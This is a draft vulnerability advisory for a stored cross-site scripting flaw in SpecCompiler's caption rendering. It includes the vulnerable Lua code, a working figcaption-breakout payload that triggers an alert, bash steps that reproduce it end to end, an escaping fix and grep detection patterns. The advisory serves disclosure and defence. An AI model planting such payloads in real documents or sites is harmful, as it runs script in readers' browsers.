# Security Advisory — Stored Cross-Site Scripting (XSS) via the float `caption` attribute in SpecCompiler

![CWE-79](https://img.shields.io/badge/CWE--79-555555?style=flat-square) ![STORED_XSS](https://img.shields.io/badge/STORED_XSS-orange?style=flat-square) ![Severity Medium](https://img.shields.io/badge/SEVERITY-Medium-orange?style=flat-square&labelColor=555555) ![Status Reported](https://img.shields.io/badge/STATUS-Reported%2012--19--2026-blue?style=flat-square)

> **Publication date:** 12/19/2026
> **Last updated:** 12/19/2026
> **Severity:** Medium
> **CVSS:** 6.1 — `CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N`
> **CWE:** CWE-79 — Improper Neutralization of Input During Web Page Generation ('Cross-site Scripting')
> **Status:** Draft — reported to the maintainer on 12/19/2026 (awaiting response); CVE request in progress at VulDB
> **Affected versions:** v0.7 and earlier
> **Vendor Resolved new version:** [to be confirmed]

---

## 1. Executive summary

SpecCompiler renders float captions into the generated HTML using raw HTML markup assembled with `string.format`, without escaping. The caption text originates from the untrusted Markdown document (the float's `caption` attribute) and is emitted into a `<figcaption>` element. A caption containing `</figcaption>` and arbitrary HTML/JS breaks out of the element and injects executable markup into the generated page. Because the generated pages are bundled into the HTML web application, the payload is stored and executes in the browser of any user who opens the generated site — a stored XSS. The issue was reproduced end-to-end with the real HTML filter and the full pipeline.

This injection point is **self-contained**: the breakout happens inside `html_caption` via `string.format` with no escaping, so it does **not** depend on the raw-HTML passthrough (advisory `08`). It would remain exploitable even if raw HTML blocks were stripped.

## 2. Affected products

- **Product:** SpecCompiler (SpecIR)
- **Analyzed version:** commit `5a3129f04436922bed55624963f3fdf6e1f86afa` (main, 2026-10-21)
- **Affected versions:** **v0.7 and earlier.** The same `filters/html.lua` code is present in v0.7.
- **Vendor repository:** https://github.com/SpecIR/SpecCompiler
- **Component:** `models/default/filters/html.lua` (`html_caption`, `convert_caption_div`), fed from `src/pipeline/emit/emit_float.lua`
- **Related advisories:** `07-stored-xss-float-label`, `11-stored-xss-section-id` (same class — unescaped user text in `html.lua`); `08-stored-xss-raw-html-passthrough` (distinct root cause)
- **Access vector:** network — the generated HTML/web app is served to and opened by a victim; the payload is embedded at build time from an untrusted document
- **Unaffected:** not assessed

## 3. Vulnerability description

During emission, a float's caption is placed into a `speccompiler-caption` Div (`emit_float.lua`). The HTML filter's `convert_caption_div` reads the caption text with `pandoc.utils.stringify` — which returns the attacker's text verbatim, including HTML metacharacters — and calls `html_caption`, which builds raw HTML with `string.format` and inserts the caption into a `<figcaption>` element without escaping. No HTML escaping is applied to the caption, prefix, separator, or counter values passed to the raw markup. A caption such as `</figcaption><img src=x onerror=alert(1)>` closes the `<figcaption>` and injects an event handler that executes when the generated page is viewed.

### Required conditions

- **Authentication:** none for the victim viewing the generated site.
- **Privilege:** none.
- **Access vector:** network — the generated web app/page is opened by the victim.
- **User interaction:** required — the victim opens the generated HTML page or web app.
- **Configuration:** an HTML output (default) is generated from an untrusted document containing a float with a malicious `caption`.

## 4. Impact

### Impact on confidentiality

Low. Script running in the victim's browser can read data accessible to the generated page and its origin.

### Impact on integrity

Low. Script can modify the page content presented to the victim.

### Impact on availability

None directly.

The scope is changed (`S:C`) because script executes in the victim's browser context (the documentation site's origin) rather than in the build environment.

## 5. Classification

### CVSS

- **CVSS 3.1:** 6.1 — `CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N`
  - `AV:N` — the generated page is delivered over the network and viewed in a browser.
  - `AC:L` — a single caption value is sufficient.
  - `PR:N` — no privileges.
  - `UI:R` — the victim must open the generated page.
  - `S:C` — script executes in the victim's browser context.
  - `C:L/I:L/A:N` — limited confidentiality and integrity impact, no direct availability impact.
- **CVSS 4.0:** to be confirmed.

### CWE

- CWE-79 — Improper Neutralization of Input During Web Page Generation ('Cross-site Scripting')

### CAPEC

- CAPEC-592 — Stored XSS

## 6. Exploitation scenario

1. The attacker prepares a Markdown document containing a float whose `caption` attribute closes the caption element and injects an HTML/JS payload, for example a source listing with `caption="</figcaption><img src=x onerror=alert(1)>"`.
2. The document is included in a project that generates an HTML output.
3. The victim builds the project and the payload is embedded, unescaped, into the generated page.
4. The victim (or any reader of the generated documentation) opens the page.
5. The injected script executes in the reader's browser.

> This is the same class of defect as the other HTML-output advisories (`07` float label/anchor, `11` section id): user-controlled text reaches raw markup without escaping. They should be addressed together by the maintainer with a shared escaping helper. It is distinct from `08` (raw HTML passthrough), which this caption breakout does not rely on.

## 7. Technical evidence

### Affected component (file:line)

- `models/default/filters/html.lua:59-66` (`html_caption`) — caption inserted into raw `<figcaption>` markup with `string.format`, no escaping.
- `models/default/filters/html.lua:225-236` (`convert_caption_div`) — caption text stringified (`pandoc.utils.stringify`) and passed to `html_caption`.
- `src/pipeline/emit/emit_float.lua:58-72` — caption placed into the `speccompiler-caption` Div.

### Vulnerable code

`models/default/filters/html.lua:59-66` at commit `5a3129f0`:

```lua
local function html_caption(prefix, counter_name, separator, caption, float_type)
    local type_class = (float_type or "figure"):lower()
    local counter_lower = (counter_name or "figure"):lower()
    return string.format(
        '<figcaption class="caption caption-%s"><span class="caption-label">%s <span class="caption-num" data-counter="%s"></span>%s</span> %s</figcaption>',
        type_class, prefix, counter_lower, separator, caption
    )
end
```

`models/default/filters/html.lua:225-236`:

```lua
local function convert_caption_div(div)
    local seq_name = get_attr(div, "seq-name") or "FIGURE"
    local prefix = get_attr(div, "prefix") or "Figure"
    local separator = get_attr(div, "separator") or ":"
    local float_type = get_attr(div, "float-type") or "FIGURE"

    -- Extract caption text from Div content
    local caption = pandoc.utils.stringify(div.content)

    -- Use CSS counters for automatic numbering (seq_name determines counter)
    return pandoc.RawBlock("html", html_caption(prefix, seq_name, separator, caption, float_type))
end
```

`src/pipeline/emit/emit_float.lua:58-72`:

```lua
    if float.caption and float.caption ~= '' then
        caption_div = pandoc.Div(
            {pandoc.Para{pandoc.Str(float.caption)}},
            pandoc.Attr("", {"speccompiler-caption"}, {
                ["seq-name"] = config.seq_name,
                ["float-id"] = ref_anchor or "",
                ["float-type"] = type_ref,
                ["float-number"] = tostring(float.number or ""),
                ["prefix"] = config.prefix,
                ["separator"] = config.separator,
                ["style"] = config.style or "Caption",
            })
        )
    end
```

Attacker-controlled Markdown:

```markdown
```src.bash:cap1{caption="</figcaption><img src=x onerror=alert('pocsan')>"}
echo "caption payload"
```
```

### Observed result

The real HTML filter produced a broken `<figcaption>` followed by the injected markup, and the payload also appears unescaped in the bundled web app:

```text
244:<figcaption class="caption caption-listing">... </figcaption><img src=x onerror=alert('pocsan')></figcaption>
index.html (app bundlado) contém o payload: 1
```

Opening `build/www/index.html` executes the handler. A packaged runner (`poc.sh`) reproduces the flow and opens the page.

### Screenshots

The screenshots below are produced by the manual walkthrough in section 8 (see the step mapping there).

<table>
  <tr>
    <td><img src="images/poc-06-caption-payload.png" alt="figcaption breakout payload in source and generated HTML" width="320"></td>
    <td><img src="images/poc-06-caption-alert.png" alt="JavaScript alert executing in the browser (manual open)" width="320"></td>
    <td><img src="images/poc-06-caption-alert-poc-script.png" alt="JavaScript alert executing when the page is opened by the packaged poc.sh runner" width="320"></td>
  </tr>
  <tr>
    <td align="center">Payload in <code>doc.md</code> / <code>project.yaml</code> (steps 1–3)</td>
    <td align="center">Injected handler executes in the browser (step 4, manual)</td>
    <td align="center">Same execution via the packaged <code>poc.sh</code> run (step 4, script)</td>
  </tr>
</table>

## 8. Proof of concept — manual walkthrough

This section is written to be executed **by hand**, one step at a time, so each step can be captured in a screenshot. Run everything in an isolated test machine or container.

> Before you start: this is a Linux/macOS `bash` walkthrough. Copy the commands exactly. After each step there is an **Expected result** block — that is the moment to take the corresponding screenshot.

**Screenshot map**

| Screenshot file | Produced by |
|---|---|
| `images/poc-06-caption-payload.png` | Steps 1–3 (the payload in the source and the raw injected markup in the generated HTML) |
| `images/poc-06-caption-alert.png` | Step 4 (the browser executing the injected handler, opened manually) |
| `images/poc-06-caption-alert-poc-script.png` | Step 4 via the packaged `poc.sh` (the runner opens the page and the handler executes) |

A packaged runner (`poc.sh`) performs all of the steps below (use `NO_OPEN=1` to skip opening the browser).

### Step 0 — Tools and environment

```bash
pandoc --version | head -1

export SPECCOMPILER_HOME="$HOME/SpecCompiler"
export VENDOR="$HOME/specc-vendor"
export SPECCOMPILER_DIST="$VENDOR"
export LUA_PATH="$SPECCOMPILER_HOME/src/?.lua;$SPECCOMPILER_HOME/src/?/init.lua;$SPECCOMPILER_HOME/?.lua;$SPECCOMPILER_HOME/?/init.lua;$VENDOR/?.lua;$VENDOR/?/init.lua;$VENDOR/slaxml/?.lua;;"
export LUA_CPATH="$VENDOR/?.so;$VENDOR/?/?.so;;"
git -C "$SPECCOMPILER_HOME" rev-parse HEAD
```

**Expected result:** the Pandoc version and the commit:
```text
5a3129f04436922bed55624963f3fdf6e1f86afa
```

### Step 1 — Project with the payload in the caption

````bash
W="$HOME/xss-caption-poc"; rm -rf "$W"; mkdir -p "$W/proj"; cd "$W/proj"

cat > project.yaml <<'YAML'
project:
  code: XSS
  name: stored XSS PoC (caption)
template: default
output_dir: build/
doc_files: [doc.md]
outputs:
  - format: html5
    path: www/{spec_id}.html
html5:
  standalone: true
YAML

cat > doc.md <<'MD'
# Stored XSS via float caption

```src.bash:cap1{caption="</figcaption><img src=x onerror=alert('pocsan')>"}
echo "caption payload"
```
MD

cat doc.md
````

**Expected result:** `doc.md` showing the float `src.bash:cap1{caption="…<img … onerror=…>"}`.

### Step 2 — Run the build

```bash
cd "$W/proj"
pandoc --from markdown --to json \
  --lua-filter "$SPECCOMPILER_HOME/src/filter.lua" \
  --metadata-file project.yaml project.yaml -o /dev/null
```

**Expected result (excerpt):**
```text
INFO  Generated html5: build/www/doc.html
INFO  [HTML-POST] Generated web app: build/www/index.html
```

### Step 3 — Evidence: the payload is raw in the HTML

```bash
grep -n "<img src=x onerror" build/www/doc.html
echo "index.html contém o payload: $(grep -c "<img src=x onerror" build/www/index.html)"
```

**Expected result:**
```text
244:<figcaption class="caption caption-listing">… </figcaption><img src=x onerror=alert('pocsan')></figcaption>
index.html contém o payload: 1
```

> **Screenshot 1 (`images/poc-06-caption-payload.png`):** the `doc.md`/`project.yaml` with the malicious `caption` and the raw injected line in the generated HTML.

### Step 4 — Execute in the browser

Open the generated web app. Because `xdg-open` is unreliable on many setups, either open the file directly with a browser or serve it over HTTP:

```bash
# Option A — browser binary
firefox "$W/proj/build/www/index.html" &
# or: chromium "$W/proj/build/www/index.html" &

# Option B — HTTP server
# cd "$W/proj/build/www" && python3 -m http.server 8000
# then open: http://localhost:8000/index.html
```

**Expected result:** opening the page triggers `alert('pocsan')` (the injected `onerror` handler runs when the broken `<img>` fails to load).

> **Screenshot 2 (`images/poc-06-caption-alert.png`):** the browser showing the `alert('pocsan')` dialog (opened manually).
>
> **Screenshot 3 (`images/poc-06-caption-alert-poc-script.png`):** the `alert('poc-san')` dialog when the page is opened by the packaged `poc.sh` runner (the script uses the marker `poc-san`); the broken-image icon of the injected `<img src=x>` is also visible next to the listing.

### Step 5 — Verify the fix (optional)

The fix in section 11 escapes the caption components before assembling the markup:

```bash
lua5.4 - <<'LUA'
local function esc(s)
  return (tostring(s or ""):gsub("[&<>\"]", { ["&"]="&amp;", ["<"]="&lt;", [">"]="&gt;", ['"']="&quot;" }))
end
local p = [[</figcaption><img src=x onerror=alert(1)>]]
local e = esc(p)
print("payload : "..p)
print("escaped : "..e)
print((e:find("[<>\"]") == nil) and "[PASS] payload neutralizado (sem metachar HTML)" or "[FAIL] ainda injetável")
LUA
```

**Expected result:**
```text
escaped : &lt;/figcaption&gt;&lt;img src=x onerror=alert(1)&gt;
[PASS] payload neutralizado (sem metachar HTML)
```

### Step 6 — Cleanup

```bash
rm -rf "$HOME/xss-caption-poc"
```

**Expected result:** no output.

### Notes and limitations

- Execution is observed in a browser; the terminal only shows that the raw payload is present in the HTML.
- If a Content-Security-Policy blocks inline handlers in a specific deployment, an equivalent payload that runs without inline handlers is used for the screenshot.
- Do not run this against systems you do not own or are not authorized to test.

## 9. Reproduction steps (summary)

1. Create a project with `project.yaml` (default template, HTML output) and a document containing a float with the malicious `caption`.
2. Run the build (or `poc.sh`).
3. Inspect the generated HTML for the broken `<figcaption>` and injected markup.
4. Open the generated page/web app and observe the injected handler executing.

## 10. Mitigation

- HTML-escape all user-controlled text at every point where raw markup is assembled in the HTML filter (caption, prefix, separator).
- Prefer constructing HTML via the Pandoc AST so escaping is handled by the writer rather than by string concatenation.
- Add a regression test that feeds a caption containing `<`, `>`, and `"` and asserts it is escaped.
- Implement one shared escaping helper in `html.lua` and apply it to the label/anchor (`07`) and section-id (`11`) sinks as well.

## 11. Fix

Recommended change: escape caption components before formatting the raw markup.

```lua
local function esc(s)
    return (tostring(s or ""):gsub("[&<>\"]", {
        ["&"] = "&amp;", ["<"] = "&lt;", [">"] = "&gt;", ['"'] = "&quot;",
    }))
end

local function html_caption(prefix, counter_name, separator, caption, float_type)
    local type_class = (float_type or "figure"):lower()
    local counter_lower = (counter_name or "figure"):lower()
    return string.format(
        '<figcaption class="caption caption-%s"><span class="caption-label">%s <span class="caption-num" data-counter="%s"></span>%s</span> %s</figcaption>',
        esc(type_class), esc(prefix), esc(counter_lower), esc(separator), esc(caption)
    )
end
```

### Implemented change

[to be completed]

## 12. Detection and indicators

- Captions containing `<`, `>`, or `"` characters in source Markdown.
- Generated HTML containing HTML tags or event handlers inside or immediately after a `<figcaption>` element.
- `onerror=`, `<script>`, or `<img` text appearing where caption text is expected.

### Example log search

```bash
# Flag suspicious caption values in sources
grep -rnE 'caption="[^"]*[<>"]' --include=*.md . 2>/dev/null
# Flag injected markup near captions in generated output
grep -rnE '</?figcaption|<script|onerror=' build/www/*.html 2>/dev/null
```

## 13. Disclosure timeline

> Fill each row as the coordinated-disclosure process advances. Do not leave this table empty
> when submitting to a CNA — at minimum the first-notification row must be dated.

| Date | Event |
|------|-------|
| 12/19/2026 | Vulnerability identified and reproduced in an isolated lab |
| 12/18/2026 | First notification sent to the maintainer |
| [DD/MM/YYYY] | Acknowledgement received |
| [DD/MM/YYYY] | Vulnerability validated |
| [DD/MM/YYYY] | CVE requested |
| [DD/MM/YYYY] | Fix available |
| [DD/MM/YYYY] | Advisory published |
| 12/19/2026 | Last update |

## 14. Vendor communication

- **Vendor:** SpecCompiler (SpecIR)
- **Private channel attempted:** [GitHub "Report a vulnerability" (Security tab) / maintainer email] — [to be completed]
- **Date of first notification:** 12/19/2026
- **Proposed disclosure deadline:** [DD/MM/YYYY] (e.g. 90 days from first contact)
- **Response status:** [to be completed]
- **Vendor position:** [to be completed]

## 15. Credits

The vulnerability was identified and reported by:

| Role | Name |
|------|------|
| Researcher (discovery and report) | Marcus Santos (M4r7vini) |

## 16. References

- CWE-79 — Improper Neutralization of Input During Web Page Generation ('Cross-site Scripting'): https://cwe.mitre.org/data/definitions/79.html
- CAPEC-592 — Stored XSS: https://capec.mitre.org/data/definitions/592.html
- OWASP — Cross Site Scripting (XSS): https://owasp.org/www-community/attacks/xss/
- Vendor repository: https://github.com/SpecIR/SpecCompiler

## 17. Revision history

| Version | Date | Description |
|---------|------|-------------|
| 1.0 | 12/19/2026 | Initial publication |

## 18. Legal notice

This advisory is published for educational, defensive, and security-improvement purposes.

The information presented was obtained in an authorized environment and disclosed responsibly or in a coordinated manner. The author does not encourage the use of this information for unauthorized access, service disruption, privacy violations, or any illegal activity.

Use of the information in this document is the sole responsibility of the reader.

## 19. Contact

- Email: marcus.vini.gyn@gmail.com

